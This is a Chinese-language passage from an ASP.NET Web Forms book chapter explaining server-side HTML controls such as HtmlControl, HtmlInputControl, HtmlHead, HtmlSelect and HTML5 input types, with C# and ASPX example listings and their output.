| --- | --- |
| `Attributes` | 返回控件定义的属性集合，可用于获取或设置属性值。该集合按名称索引。 |
| `Disabled` | 设置底层 HTML 元素的禁用状态，用于 input 和其他表单元素。 |
| `Style` | 返回将应用于元素的样式集合。我们不描述这种使用 CSS 的技术；相反，我们建议通过 CSS 类间接应用样式，我们将在本节的示例中演示这一点。 |
| `TagName` | 返回控件所呈现的 HTML 元素的标签。 |

为了演示这些属性，我们创建了一个名为 `BaseClass.aspx` 的 Web Form，其内容见清单 33-1。

***清单 33-1***。`BaseClass.aspx` 文件的内容

```aspx
<%@ Page Language="C#" AutoEventWireup="true"
    CodeBehind="BaseClass.aspx.cs" Inherits="ServerSideHtml.BaseClass" %>

<!DOCTYPE html>

<html xmlns="http://www.w3.org/1999/xhtml">
<head runat="server">
    <title></title>
    <style>
        input.user { border: medium solid black;}
    </style>
</head>
<body>
    <form id="form1" runat="server">
        <div>
            Enter your name: <input id="userInput" runat="server" />
            <button type="submit">Submit</button>
        </div>
    </form>
</body>
</html>
```

这个 Web Form 包含一个服务器端 `input` 元素，其 `id` 属性设置为 `userInput`。`id` 属性的值用作控件类字段的名称，这是一个很好的设计，使得查看特定代码隐藏语句与哪个服务器端元素相关变得容易。你可以在清单 33-2 中查看此 Web Form 的代码隐藏文件。

***清单 33-2***。`BaseClass.aspx.cs` 文件的内容

```csharp
using System;
using System.Diagnostics;

namespace ServerSideHtml {
    public partial class BaseClass : System.Web.UI.Page {

        protected void Page_Load(object sender, EventArgs e) {

            userInput.Attributes["class"] = "user";
            foreach (string key in userInput.Attributes.Keys) {
                Debug.WriteLine("Attribute {0}: {1}", key, userInput.Attributes[key]);
            }

            Debug.WriteLine(string.Format("Tag Name: {0}", userInput.TagName));
        }
    }
}
```

我们不赞成通过 `HtmlControl.Style` 属性或标记中的 HTML `style` 属性直接将 CSS 样式应用于元素——这会使 HTML 更难阅读，并且更难更改 CSS 以适应不同的目标平台或支持 UI 刷新。相反，我们更倾向于在 `style` 元素中使用 CSS 选择器，根据元素类型或它们被分配到的类来应用样式。

你可以在清单中看到我们如何将基于类的 CSS 方法应用于服务器端控件。我们使用 `Attributes` 集合将 `class` 属性设置为 `user`，这对应于我们在 `BaseClass.aspx` 文件的 `style` 元素中定义的样式。我们建议你在自己的项目中遵循这种方法。

为了完成这个示例，我们将服务器端元素定义的属性枚举到 Visual Studio 的 `Output` 窗口，以及该属性的标签。你可以通过启动应用程序并请求 `BaseClass.aspx` Web Form 来查看 CSS 是如何应用的，如图 33-1 所示。

![9781430242543_Fig33-01.jpg](img/9781430242543_Fig33-01.jpg)

图 33-1。通过服务器端 HTML 元素的 class 属性应用 CSS

你还会在 Visual Studio 的 `Output` 窗口中看到以下内容：

```
Attribute type: text
Attribute class: user
Tag Name: input
```

请注意，我们枚举的一些元素是在 `BaseClass.aspx` 文件中声明性定义的，而其他元素是通过控件类以编程方式定义的——使用这种控件的一个好处是，它的状态与声明性 HTML 元素保持同步。

![image](img/sq.jpg) **注意**：我们为本章中创建的所有服务器端 HTML 元素都分配了 `id` 属性。这不是必需的，如果你省略了 `id` 属性，ASP.NET Framework 会为你生成一个。自动生成的名称使得在代码隐藏类中直接引用相应的控件对象变得更加困难（因为你不知道字段名称），但在以编程方式生成大量元素时会很有帮助。当你不知道控件的 ID 时，你仍然可以使用我们在第 29 章中描述的技术来定位它，以导航控件层次结构。

### 使用容器元素

许多 HTML 元素，例如 `body`、`div` 和 `form`，可以充当其他元素或文本的容器。这些元素被合理地称为*容器元素*，表示它们的控件派生自抽象类 `HtmlContainerControl`，而该类又派生自 `HtmlControl`。`HtmlContainerControl` 类定义了两个额外的属性，如表 33-2 所述。

表 33-2。`HtmlContainerControl` 类定义的属性

| 名称 | 描述 |
| --- | --- |
| `InnerText` | 返回容器元素的文本内容。 |
| `InnerHtml` | 返回容器元素的 HTML 内容。 |

这两个属性之间的区别在于，`InnerText` 值经过编码，可以安全地显示为浏览器中另一个元素的内容。`InnerHtml` 属性不执行编码，应谨慎使用。

![image](img/sq.jpg) **提示**：这些属性的名称与 DOM 中元素使用的名称相对应，你可能在客户端 JavaScript 项目中认识它们。然而，控件属性的工作方式并不完全相同。

这些属性仅在容器元素不包含代码块、控件或服务器端 HTML 元素时才有效，这使得这些属性的实用性不如预期。如果在包含另一个控件或服务器端 HTML 元素的控件上使用这些属性，将会抛出异常。



如果元素包含代码片段，则不会引发异常，但`InnerText`和`InnerHtml`属性会返回空字符串，这是因为在从 Web Forms 生成的类中处理代码片段的方式所致（有关概述，请参阅第 12 章）。作为演示，我们创建了一个名为`Container.aspx`的 Web Form，您可以在清单 33-3 中看到它。

**清单 33-3**。`Container.aspx`文件的内容

```
<%@ Page Language="C#" AutoEventWireup="true"
    CodeBehind="Container.aspx.cs" Inherits="ServerSideHtml.Container" %>

<!DOCTYPE html>

<html xmlns=" http://www.w3.org/1999/xhtml ">
<head runat="server">
    <title></title>
    <style> span {display: inline-block;} </style>
</head>
<body>
    <div id="outerDiv" runat="server">
        This is some text
        <span id="spanElem" runat="server">
            This is a span element <%= DateTime.Now %>
        </span>
        <div id="innerDiv" runat="server">
            This is the inner div element
        </div>
    </div>
</body>
</html>
```

此类包含多个`div`和`span`元素，这两种类型的元素都是容器。您可以在清单 33-4 中看到我们如何处理这些元素，该清单显示了`Container.aspx.cs`代码隐藏文件的内容。

**清单 33-4**。`Container.aspx.cs`代码隐藏文件的内容

```
using System;
using System.Diagnostics;
using System.Web.UI;
using System.Web.UI.HtmlControls;

namespace ServerSideHtml {
    public partial class Container : System.Web.UI.Page {

        protected void Page_Load(object sender, EventArgs e) {
            ProcessContainerControl(outerDiv);
        }

        protected void ProcessContainerControl(HtmlContainerControl c) {
            bool isLiteral = IsLiteralContent(c);
            Debug.WriteLine("ID: {0} Literal: {1}, InnerText: {2}",
                c.ID, isLiteral, isLiteral ? c.InnerText.Trim() : "N/A");
            foreach (Control child in c.Controls) {
                if (child is HtmlContainerControl) {
                    ProcessContainerControl(child as HtmlContainerControl);
                }
            }
        }

        protected bool IsLiteralContent(Control c) {
            return c.Controls != null && c.Controls.Count == 1
                && c.Controls[0] is LiteralControl;
        }
    }
}
```

这里我们创建了一个名为`IsLiteralContent`的方法，它模仿了`Control`类定义的同名`protected`方法。我们知道，如果`Controls`集合包含单个`LiteralControl`对象，则服务器端元素包含文本内容。如果是这种情况，我们可以读取`InnerText`或`InnerHtml`属性的值而不会触发异常（尽管我们仍然无法获得包含代码片段输出的值）。

响应`Load`事件，我们调用`ProcessContainerControl`方法，该方法用于写出顶级`div`元素及其每个服务器端子元素的详细信息。如果您启动应用程序并请求`Container.aspx` Web Form，您将得到以下输出：

```
ID: outerDiv Literal: False, InnerText: N/A
ID: spanElem Literal: False, InnerText: N/A
ID: innerDiv Literal: True, InnerText: This is the inner div element
```

如您所见，只有`innerDiv`元素可以与`InnerHtml`和`InnerText`属性一起使用。我们将在本章后面介绍代表容器元素的不同服务器端控件时，再回过头来讨论这些属性。

### 设置容器元素的内容

尽管在读取`HtmlContainerControl`及其派生类定义的属性值时必须小心，但`InnerText`和`InnerHtml`属性在设置值时更容易使用且更有用，它们提供了一种无需使用代码片段即可在响应中设置内容的简便方法。在清单 33-5 中，您可以看到我们如何更新`Container.aspx.cs`代码隐藏文件以编程方式设置服务器端元素的内容。

**清单 33-5**。在`Container.aspx.cs`文件中设置`HtmlContainerControl`属性的值

```
using System;

namespace ServerSideHtml {
    public partial class Container : System.Web.UI.Page {

        protected void Page_Load(object sender, EventArgs e) {
            outerDiv.InnerText = "<b>This is the div element</b>";
        }
    }
}
```

我们不能使用`InnerText`或`InnerHtml`属性来设置包含代码片段的服务器端 HTML 元素的内容（如果尝试，将抛出异常），但您可以看到我们如何使用`InnerText`属性替换`outerDiv`元素的内容。这会移除任何现有的文本内容、嵌套元素和控件，并用我们指定的文本内容替换它们。我们使用了`InnerText`属性，以便我们设置的值被编码，从而不安全的内容将被正确编码，如图 33-2 所示。

![9781430242543_Fig33-02.jpg](img/9781430242543_Fig33-02.jpg)

**图 33-2**。使用`InnerText`属性设置服务器端元素的内容

![image](img/sq.jpg) **提示** 无法使用`InnerHtml`或`InnerText`属性创建新的服务器端元素。如果要创建新控件，则需要使用第 29 章中演示的编程技术。

### 使用页面结构元素

某些 HTML 元素（例如`head`和`body`）有助于定义 HTML 文档的结构。当 Visual Studio 创建新的 Web Form 时，其中一个元素会应用`runat`属性，从而使其成为服务器端元素并由控件表示。您可以在清单 33-6 中看到这一点，该清单显示了我们添加到示例项目中的名为`Structure.aspx`的 Web Form 的初始内容，并添加了一些占位符文本。

**清单 33-6**。`Structure.aspx`文件的内容

```
<%@ Page Language="C#" AutoEventWireup="true"
     CodeBehind="Structure.aspx.cs" Inherits="ServerSideHtml.Structure" %>

<!DOCTYPE html>

<html xmlns=" http://www.w3.org/1999/xhtml ">
<head runat="server">
    <title></title>
</head>
<body>
    <form id="form1" runat="server">
        <div>
            This is the Structure.aspx Web Form
        </div>
    </form>
</body>
</html>
```

请注意，`head`元素具有`runat`属性——此元素由`HtmlHead`控件表示，该控件定义了表 33-3 中所示的属性。

**表 33-3**。`HtmlHead`类定义的属性

| 名称 | 描述 |
| --- | --- |
| `Description` | 设置`meta`元素上的`description`属性。 |
| `Keywords` | 设置`keywords meta`元素。 |
| `StyleSheet` | 提供对创建 CSS 样式表机制的访问。 |
| `Title` | 设置`title`元素的内容。 |

`Structure.aspx`文件中的`head`元素没有`id`属性，这意味着我们无法通过字段引用它。相反，我们使用`Page.Header`属性来获取当前响应的`HtmlHead`控件，如清单 33-7 所示。



### xhtml#list7)，展示了 `Structure.aspx.cs` 代码隐藏文件的内容。

***列表 33-7***。Structure.aspx.cs 文件的内容

```
using System;

namespace ServerSideHtml {
    public partial class Structure : System.Web.UI.Page {

        protected void Page_Load(object sender, EventArgs e) {
            Header.Description = "一个简单的示例";
            Header.Title = "结构元素";
            Header.Keywords = "ASP.NET, HTML, 示例, Apress";
        }
    }
}
```

启动应用程序，请求 `Structure.aspx` Web 窗体，并查看浏览器中显示的源 HTML，即可看到效果。您将看到 `head` 元素如下所示：

```
...
<head>
    <title>结构元素</title>
    <meta name="description" content="一个简单的示例" />
    <meta name="keywords" content="ASP.NET, HTML, 示例, Apress" />
</head>
...
```

我们还可以使用另外两个控件来控制所生成 HTML 文档的结构——`HtmlElement` 和 `HtmlMeta`——但我们需要分别手动将 `runat` 属性应用于 `html` 和 `meta` 元素，如列表 33-8 所示。

***列表 33-8***。在 Structure.aspx.cs 文件中创建服务器端 html 和 meta 元素

```
<%@ Page Language="C#" AutoEventWireup="true"
     CodeBehind="Structure.aspx.cs" Inherits="ServerSideHtml.Structure" %>

<!DOCTYPE html>

<html xmlns=" http://www.w3.org/1999/xhtml " runat="server" id="dochead">
<head runat="server">
    <meta name="author" content="Freeman, MacDonald" id="authorMeta" runat="server" />
    <title></title>
</head>
<body>
    <form id="form1" runat="server">
        <div>
            这是 Structure.aspx Web 窗体
        </div>
    </form>
</body>
</html>
```

表 33-4 总结了 `HtmlElement` 和 `HtmlMeta` 类。大多数 HTML 元素控件遵循相同的模式：它们代表一个或多个 HTML 元素，定义一个或多个与元素属性相对应的属性，并且派生自 `HtmlControl` 或 `HtmlContainerControl` 类（表明支持 `InnerText` 和 `InnerHtml` 属性）。

表 33-4。页面结构控件类

| 名称 | 元素 | 属性 | 容器 |
| --- | --- | --- | --- |
| `HtmlElement` | `html` | `Manifest` | 是 |
| `HtmlMeta` | `meta` | `Content`, `HttpEquiv`, `Name`, `Scheme` | 否 |

### 使用表单元素

服务器端 HTML 表单元素可以使处理表单更简单，更容易获取用户提交的数据，并使表单具有状态，以便用户输入的值会显示在响应中。我们在第 30 章中解释了如何使用服务器端 `form` 元素和 `HtmlForm` 控件，在本章中，我们将介绍在提交 `form` 时可用于捕获数据的元素。

### 使用 input 元素

`input` 元素是表单元素中使用最广泛的，不同类型的 `input` 通过 `type` 属性进行配置。ASP.NET 通过定义一个用于所有 `input` 元素的抽象基类来处理这种灵活性，然后派生该类以创建代表不同 `type` 属性值的类。基类是 `HtmlInputControl`，它派生自 `HtmlControl`，并定义了表 33-5 中描述的属性。

表 33-5。HtmlInputControl 类定义的属性

| 名称 | 描述 |
| --- | --- |
| `Name` | 获取或设置 `name` 属性。 |
| `Type` | 获取或设置 `type` 属性。 |
| `Value` | 获取或设置 `value` 属性。 |

我们不能创建 `HtmlInputControl` 类的实例，但它确实为我们提供了一个抽象点，通过它我们可以处理所有不同的子类，而无需处理单个类。作为演示，我们创建了一个名为 `SimpleForm.aspx` 的 Web 窗体，您可以在列表 33-9 中看到其内容。

***列表 33-9***。SimpleForm.aspx 文件的内容

```
<%@ Page Language="C#" AutoEventWireup="true"
    CodeBehind="SimpleForm.aspx.cs" Inherits="ServerSideHtml.SimpleForm" %>

<!DOCTYPE html>

<html xmlns=" http://www.w3.org/1999/xhtml ">
<head runat="server">
    <title></title>
    <style> div { margin: 10px;} </style>
</head>
<body>
    <form id="form1" runat="server">
        <div>姓名: <input id="name" value="Bob" runat="server" /></div>
        <div>密码:
            <input id="pass" type="password" value="secret" runat="server"/>
        </div>
        <div>
            <input id="hiddenValue" type="hidden" value="true" runat="server"/>
            <input id="button" type="submit" value="提交" />
        </div>
    </form>
</body>
</html>
```

此 Web 窗体包含三个服务器端 `input` 元素，每个元素具有不同的 `type` 属性值（省略 `type` 属性等同于将其设置为 `text`）。在列表 33-10 中，您可以看到我们如何在代码隐藏类中使用 `HtmlInputControl` 类来处理所有三种类型。

***列表 33-10***。SimpleForm.aspx.cs 文件的内容

```
using System;
using System.Diagnostics;
using System.Web.UI;
using System.Web.UI.HtmlControls;

namespace ServerSideHtml {
    public partial class SimpleForm : System.Web.UI.Page {
        protected void Page_Load(object sender, EventArgs e) {
            foreach (Control c in Form.Controls) {
                HtmlInputControl ic = c as HtmlInputControl;
                if (ic != null) {
                    Debug.WriteLine("名称: {0}, 值 {1}", ic.Name, ic.Value);
                }
            }
        }
    }
}
```

代码隐藏类使用 `Page.Form` 属性获取代表服务器端 `form` 元素的 `HtmlForm` 对象。我们使用 `Controls` 属性获取 `HtmlForm` 包含的控件对象集合，并枚举它们，查找 `HtmlInputControl` 类的实例。当找到 `HtmlInputControl` 对象时，我们将 `Name` 和 `Value` 属性的值写入 Visual Studio 的 `输出` 窗口。如果您启动应用程序并请求 `SimpleForm.aspx` Web 窗体，您将看到以下输出：

```
名称: name, 值 Bob
名称: pass, 值 secret
名称: hiddenValue, 值 true
```

此输出在请求 Web 窗体时生成。如果您在浏览器中编辑这些值并单击 `提交` 按钮，您将看到反映您所提供值的进一步输出。

![image](img/sq.jpg) **提示** 请注意，我们在 `SimpleForm.aspx` Web 窗体中混合使用了常规和服务器端 `input` 元素。`type` 为 `submit` 的 `input` 元素由浏览器显示为用于将表单提交到服务器的按钮，但不会创建 `HtmlInputControl` 字段来表示它，因为我们没有应用 `runat` 属性——但我们仍然可以通过 `HttpRequest.Form` 集合访问该 `input` 元素的详细信息，如第 30 章所述。

### 使用服务器端 INPUT 元素的技巧与提示

服务器端 `input` 元素看起来与常规元素相似，但有一些需要注意的奇怪之处。当我们声明服务器端 `input` 元素时，我们不会设置 `name` 属性的值。



代表该元素的控制类会在渲染响应时，基于`id`属性值自动生成`name`属性值，从而确保不会遇到我们在第 30 章中描述的任何冲突问题。这意味着像这样的服务端元素：
```
<input id="name" value="Bob" runat="server" />
```
在发送到浏览器的 HTML 中会被渲染为：
```
<input name="name" type="text" id="name" value="Bob" />
```
你*可以*在声明元素时指定`name`属性，但在发送到浏览器的 HTML 中，该属性会被控制类生成的值覆盖。

在处理服务端`input`元素时，我们无需担心区分`POST`和`PostBack`请求，因为代表`input`元素的类在处理请求时会为我们找到合适的值。这带来的一个副作用是，我们始终可以读取`HtmlInputControl`对象的`Value`属性，但获取到的值取决于正在处理的请求类型。对于回发请求，我们会收到用户提供的值；但对于其他请求（主要是非表单提交的`GET`请求），`Value`属性将返回`input`元素的`value`属性内容。你可以在`SimpleForm.aspx` Web 窗体中看到这一效果：当首次请求该 Web 窗体时（而不仅仅是在提交表单时），默认的`input`元素值会被写入 Visual Studio 输出窗口。（通过检查`IsPostBack`属性可以避免这种情况。）

最后，`HtmlInputControl`的一个子类存在一种细微的行为，可能会引起混淆。当你首次请求`SimpleForm.aspx` Web 窗体时可以看到这一点。类型为`password`的`input`元素声明时带有`value`属性，值为`secret`，如下所示：
```
<input id="pass" type="password" value="secret" runat="server"/>
```
在发送到浏览器的 HTML 中，`value`属性被省略了，如下所示：
```
<input name="pass" type="password" id="pass" />
```
我们推测这样做的目的是防止应用程序无意中泄露密码——但无论原因如何，这是一种未记录的行为，与常规`input`元素的工作方式不符，并且在你首次遇到时可能会感到困惑。

### 使用类型特定的控制类

在使用抽象类`HtmlInputControl`时，我们无需知道具体使用的是哪个控制类，就能获取和设置每个`input`元素的`name`和`value`属性——大多数情况下，处理表单数据时我们只需要做到这些。

话虽如此，如果我们想执行比提取表单数据值更复杂的操作，了解哪些类映射到哪些`type`值会很有用。表 33-6 列出了`HtmlInputControl`的不同子类及其所代表的`input`元素类型。

表 33-6. 用于表示输入元素的控制类

| 类 | 类型 | 属性 |
| --- | --- | --- |
| `HtmlInputButton` | `button`, `submit`, `reset` | 无 |
| `HtmlInputReset` | `reset` | 无 |
| `HtmlInputSubmit` | `submit` | 无 |
| `HtmlInputCheckBox` | `checkbox` | `Checked` |
| `HtmlInputFile` | `file` | `Accept`, `MaxLength`, `PostedFile`, `Size`, `Value` |
| `HtmlInputHidden` | `hidden` | 无 |
| `HtmlInputImage` | `image` | 无 |
| `HtmlInputRadioButton` | `radio` | `Checked` |
| `HtmlInputText` | `text`, `password` | `MaxLength`, `Size` |
| `HtmlInputPassword` | `password` | 无 |
| `HtmlInputGenericControl` | HTML5 `input`类型 | 无——关于 HTML5 `input`元素类型的支持详情，请参见“使用 HTML5 表单特性”部分 |

另外还有三个派生类：`HtmlInputReset`和`HtmlInputSubmit`派生自`HtmlInputButton`，`HtmlInputPassword`派生自`HtmlInputText`。

![image](img/sq.jpg) **提示** 代表可提交表单元素的控件定义了两个表中未列出的属性：`CausesValidation`和`ValidationGroup`。这些属性与数据验证相关，我们在第 34 章中进行了描述。

我们需要了解不同控制类如何映射到输入元素类型的主要原因是为了能够以编程方式生成表单，这要求我们为要创建的`input`元素类型实例化正确的控制类。作为演示，清单 33-11 显示了添加到示例项目中的`CreateForm.aspx` Web 窗体的内容。

***清单 33-11***. `CreateForm.aspx`文件的内容
```
<%@ Page Language="C#" AutoEventWireup="true"
    CodeBehind="CreateForm.aspx.cs" Inherits="ServerSideHtml.CreateForm" %>

<!DOCTYPE html>

<html xmlns="http://www.w3.org/1999/xhtml">
<head runat="server">
    <title></title>
    <style> div { margin: 10px;} </style>
</head>
<body>
    <form id="form1" runat="server">
        <div id="nameDiv" runat="server">Name:</div>
        <div id="passDiv" runat="server">Password: </div>
        <div id="hiddenAndButtonDiv" runat="server"></div>
    </form>
</body>
</html>
```
该 Web 窗体中的`form`元素包含多个服务端`div`元素，其中包含文本字面量。我们在代码隐藏类中以编程方式创建`input`元素，如清单 33-12 所示。

***清单 33-12***. `CreateForm.aspx.cs`代码隐藏文件的内容
```
using System;
using System.Web.UI;
using System.Web.UI.HtmlControls;

namespace ServerSideHtml
{
    public partial class CreateForm : System.Web.UI.Page {

        protected void Page_Load(object sender, EventArgs e) {
            HtmlInputText textInput = new HtmlInputText { ID = "name", Value = "Bob" };
            nameDiv.Controls.Add(textInput);

            HtmlInputPassword passInput
                = new HtmlInputPassword { ID = "pass", Value = "secret" };
            passDiv.Controls.Add(passInput);

            hiddenAndButtonDiv.InnerHtml
                = "<input id=\"button\" type=\"submit\" value=\"Submit\" />";
            HtmlInputHidden hiddenInput
                = new HtmlInputHidden { ID = "hiddenValue", Value = "true" };
            hiddenAndButtonDiv.Controls.Add(hiddenInput);
        }
    }
}
```
我们创建所需不同控制类的实例，并通过设置`ID`和`Value`属性来配置它们。当然，我们无需设置`type`属性，因为这会根据我们使用的类自动设置。请注意，我们使用包含`div`元素的`InnerHtml`属性，将类型为`submit`的`input`元素配置为字面量字符串。我们本可以使用`HtmlInputSubmit`类来创建服务端元素，但想演示即使以编程方式创建 HTML 元素，也可以混合使用字面量和动态内容。

![image](img/sq.jpg) **警告** 使用此技术时，请确保在添加控件之前使用`InnerText`或`InnerHtml`属性；否则，在设置属性值时它们会被替换。

### 使用 HTML5 表单特性

HTML5 为表单引入了一些新特性，包括一些新的`input`元素类型。在撰写本文时，浏览器对这些新类型的支持有限且不一致，但正在逐步改善。ASP.NET 并未为每种新的`input`元素类型定义`HtmlInputControl`的子类。



相反，`HtmlInputGenericControl` 类用于表示那些未被表 33-6 中列出的其他类所处理的任何 `input` 元素。这并不像听起来那么局限，你可以轻松利用 HTML5 表单特性，同时使用声明式元素和代码隐藏类。作为演示，我们创建了一个名为 `Form5.aspx` 的 Web 表单，其内容如代码清单 33-13 所示。

***代码清单 33-13***。`Form5.aspx` 文件的内容

```
<%@ Page Language="C#" AutoEventWireup="true"
    CodeBehind="Form5.aspx.cs" Inherits="ServerSideHtml.Form5" %>

<!DOCTYPE html>

<html xmlns=" http://www.w3.org/1999/xhtml ">
<head runat="server">
    <title></title>
    <style> input[type=range] { margin-left: 10px; width: 200px;}</style>
</head>
<body>
    <form id="form1" runat="server">
        <div>
            Number 1:
            <input id="userVal" type="range" step="5" min="50" max="100" runat="server"/>
        </div>
        <div id="inputContainer" runat="server">Number 2:</div>
        <button type="submit">Submit</button>
    </form>
</body>
</html>
```

![image](img/sq.jpg) **注意** 如前所述，本讨论不涉及单个 HTML 元素或 HTML5 特性的细节。如需详细信息，请参阅 `w3.org` 上的 HTML 规范，或阅读 Adam 的著作 *The Definitive Guide to HTML5*。

这个 Web 表单包含一个 `type` 属性为 `range` 的 `input` 元素，这是 HTML5 支持的新值之一。这种 `input` 类型允许用户从由 `min` 和 `max` 属性定义的范围内选取一个数值，增量由 `step` 属性指定。如果你创建这个 Web 表单，然后查看 `Form5.aspx.designer.cs` 文件，你会看到 `HtmlInputGenericControl` 类被选中来表示服务器端元素：

```
...
protected System.Web.UI.HtmlControls.HtmlInputGenericControl userVal;
...
```

我们通过 `Value` 属性获取用户指定的值，这与处理其他 `input` 元素类型的方式相同，如代码清单 33-14 所示。

***代码清单 33-14***。`Form5.aspx.cs` 代码隐藏类的内容

```
using System;
using System.Diagnostics;
using System.Web.UI.HtmlControls;

namespace ServerSideHtml {
    public partial class Form5 : System.Web.UI.Page {

        protected void Page_Load(object sender, EventArgs e) {
            HtmlInputGenericControl rangeInput
                = new HtmlInputGenericControl("range") { ID = "userVal2" };
            rangeInput.Attributes["step"] = "5";
            rangeInput.Attributes["min"] = "50";
            rangeInput.Attributes["max"] = "100";
            inputContainer.Controls.Add(rangeInput);

            if (IsPostBack) {
                Debug.WriteLine(string.Format("Value 1: {0}", userVal.Value));
                Debug.WriteLine(string.Format("Value 2: {0}", Request["userVal2"]));
            }
        }
    }
}
```

我们还使用代码隐藏类以编程方式创建了相同类型的 `input` 元素。我们创建了一个新的 `HtmlInputGenericControl` 类实例，并将 `type` 属性的值作为构造函数参数传入。`HtmlInputGenericControl` 类并未为 HTML5 为 `input` 元素定义的任何新属性定义属性，但我们可以使用 `HtmlControl` 类定义的 `Attributes` 集合来配置所需内容，正如本章前面所述。

![image](img/sq.jpg) **警告** 请注意，我们是从请求中获取动态创建的 input 元素的值，而不是从 `HtmlInputGenericControl` 对象中获取。

如果你读取控件对象的 `Value` 属性，你将获得用户在上一次请求中提供的值（如果这是 Web 表单的初始 GET 请求，则为 `null`）。

主流浏览器处理新的 `input` 元素类型的方式各不相同（有些甚至被忽略并视为 `text` 类型），但你可以通过启动应用程序并请求 `Form5.aspx` Web 表单来了解 Internet Explorer 10 如何处理 `range` 类型，如图 图 33-3 所示。

![9781430242543_Fig33-03.jpg](img/9781430242543_Fig33-03.jpg)

图 33-3。Internet Explorer 10 中显示的 range 输入元素类型

![image](img/sq.jpg) **提示** 对新的 HTML5 `input` 元素类型的支持非常不完善，我们建议避免使用它们，转而使用客户端 UI 工具包，例如 jQuery UI。你可以在 `jqueryui.com` 上了解更多信息，或者阅读 Adam 的著作 *Pro jQuery*（Apress，2012），该书涵盖了 jQuery、jQuery UI 和 jQuery Mobile。

### 使用其他表单元素

ASP.NET 定义了用于表示表单中常用的其他三个元素的控件，如表 33-7 所述。

表 33-7。用于表示其他表单元素的控件类

![image](img/Table33-7.jpg)

`HtmlButton` 和 `HtmlTextArea` 控件遵循我们在前面示例中演示的标准模式，但 `HtmlSelect` 控件定义了一些额外的成员，以帮助从代码隐藏类操作该控件。我们在表 33-8 中描述了这些方法和属性。

表 33-8。`HtmlSelect` 控件定义的额外方法和属性

| 名称 | 描述 |
| --- | --- |
| `ClearSelection()` | 从所有 `option` 元素中移除 `selected` 属性。 |
| `Select(indices)` | 将 `selected` 属性应用于指定索引处的 `option` 元素，索引以 `int` 数组形式表示。 |
| `Items` | 返回一个对象集合，这些对象表示 `select` 元素包含的 `option` 元素。 |
| `SelectedIndex` / `SelectedIndices` | 返回被选中的 `option` 元素的索引。 |

`Items` 属性返回一个 `System.Web.UI.WebControl.ListItem` 对象的集合，这些对象用于表示 `select` 元素包含的 `option` 元素。`ListItem` 类定义了表 33-9 中描述的属性。

表 33-9。`ListItem` 类定义的属性

| 名称 | 描述 |
| --- | --- |
| `Attributes` | 返回一个按名称索引的属性值集合；此集合的使用方式与本章前面演示的 `Control.Attributes` 集合相同。 |
| `Selected` | 获取或设置与 `ListItem` 对象对应的 `option` 元素是否将应用 selected 属性。 |
| `Text` | 获取或设置 `ListItem` 所表示的 option 元素显示的文本。 |
| `Value` | 获取或设置当表单提交时，如果 `ListItem` 对象表示的 `option` 元素被选中，则由 `select` 元素提交的值。 |

使用这些表中描述的属性和方法，我们可以使用 `HtmlSelect` 控件类来操作服务器端的 `select` 元素。作为演示，我们在示例项目中添加了一个名为 `Select.aspx` 的 Web 表单，其内容如代码清单 33-15 所示。

***代码清单 33-15***。`Select.aspx` 文件的内容

```
<%@ Page Language="C#" AutoEventWireup="true"
    CodeBehind="Select.aspx.cs" Inherits="ServerSideHtml.Select" %>

<!DOCTYPE html>

<html xmlns=" http://www.w3.
```


```html
<!DOCTYPE html>
<html xmlns="http://www.w3.org/1999/xhtml">
<head runat="server">
    <title></title>
    <style>
        div { margin-top: 10px; }
    </style>
</head>
<body>
    <form id="form1" runat="server">
        <div>
            选择颜色：
            <select id="colorSelect" runat="server">
                <option value="red">红色</option>
                <option value="green" selected="selected">绿色</option>
                <option value="blue">蓝色</option>
            </select>
        </div>
        <div id="container" runat="server">
            选择颜色：
        </div>
        <button type="submit">提交</button>
    </form>
</body>
</html>
```

此 Web 窗体包含一个服务器端 `select` 元素，其中包含三个 `option` 元素。我们还定义了一个服务器端 `div` 元素，将其用作 `select` 元素的容器，我们将通过实例化 `HtmlSelect` 类以编程方式创建该元素。您可以在清单 33-16 中了解如何从 Web 窗体的 `select` 元素中获取值并创建新元素，该清单展示了 `Select.aspx.cs` 代码隐藏文件的内容。

**清单 33-16**。`Select.aspx.cs` 文件的内容

```csharp
using System;
using System.Diagnostics;
using System.Web.UI.HtmlControls;
using System.Web.UI.WebControls;

namespace ServerSideHtml {
    public partial class Select : System.Web.UI.Page {

        protected void Page_Load(object sender, EventArgs e) {

            HtmlSelect select = new HtmlSelect { ID = "colorSelect2"};
            select.Items.Add(new ListItem { Text = "红色", Value = "red" });
            select.Items.Add(new ListItem { Text = "绿色", Value = "green",
                Selected = true });
            select.Items.Add(new ListItem { Text = "蓝色", Value = "blue" });
            container.Controls.Add(select);

            if (IsPostBack) {
                Debug.WriteLine(string.Format("colorSelect: {0}", colorSelect.Value));
                Debug.WriteLine(string.Format("colorSelect: {0}",
                    colorSelect.Items[colorSelect.SelectedIndex].Text));
                Debug.WriteLine(string.Format("colorSelect2: {0}",
                    Request.Form["colorSelect2"]));
            }

        }
    }
}
```

我们创建一个 `HtmlSelect` 对象，并用 `ListItem` 实例填充 `Items` 集合，以复制 `ASPX` 文件中的 `select` 和 `option` 元素。处理回发请求时，我们会将用户选择的详细信息写入 Visual Studio 输出窗口。`HtmlSelect.Value` 属性方便地返回代表所选 `option` 元素的 `ListItem` 对象的 `Value` 属性，但如果需要更多详细信息，我们必须从 `Items` 集合中检索 `ListItem`；我们通过以下代码实现：

```csharp
...
Debug.WriteLine(string.Format("colorSelect: {0}",
    colorSelect.Items[colorSelect.SelectedIndex].Text));
....
```

您也可以使用此技术更改 `ListItem` 对象生成的 `option` 元素所显示的值。最后，请注意，我们必须通过 `HttpRequest` 对象获取以编程方式创建的 `select` 元素的值，就像我们在上一节动态创建 `input` 元素时所做的那样。

### 使用 HTML 表格

HTML `table` 元素用于显示数据并为 HTML 文档添加结构，尽管 HTML5 定义了一些有用的布局特性，旨在减少使用表格进行布局。表 33-10 描述了代表 `table` 元素及其包含元素的控件。（我们省略了用于直接向 `table` 元素应用样式的属性——这些属性已被弃用，我们建议您通过 CSS 选择器应用样式。）

**表 33-10**。用于表示表格元素的控件类

![image](img/Table33-10.jpg)

`HtmlTable` 类定义的 `Rows` 属性并不对应 `table` 元素上的属性——相反，它返回一个 `HtmlTableRow` 对象的集合，这些对象代表 `table` 包含的 `tr` 元素。同样，`HtmlTableRow.Cells` 属性返回一个 `HtmlTableCell` 对象的集合，这些对象代表给定 `tr` 元素包含的 `th` 和 `td` 元素。有多种使用这些类和服务器端元素来处理表格的方法，如下所述。

#### 枚举表格

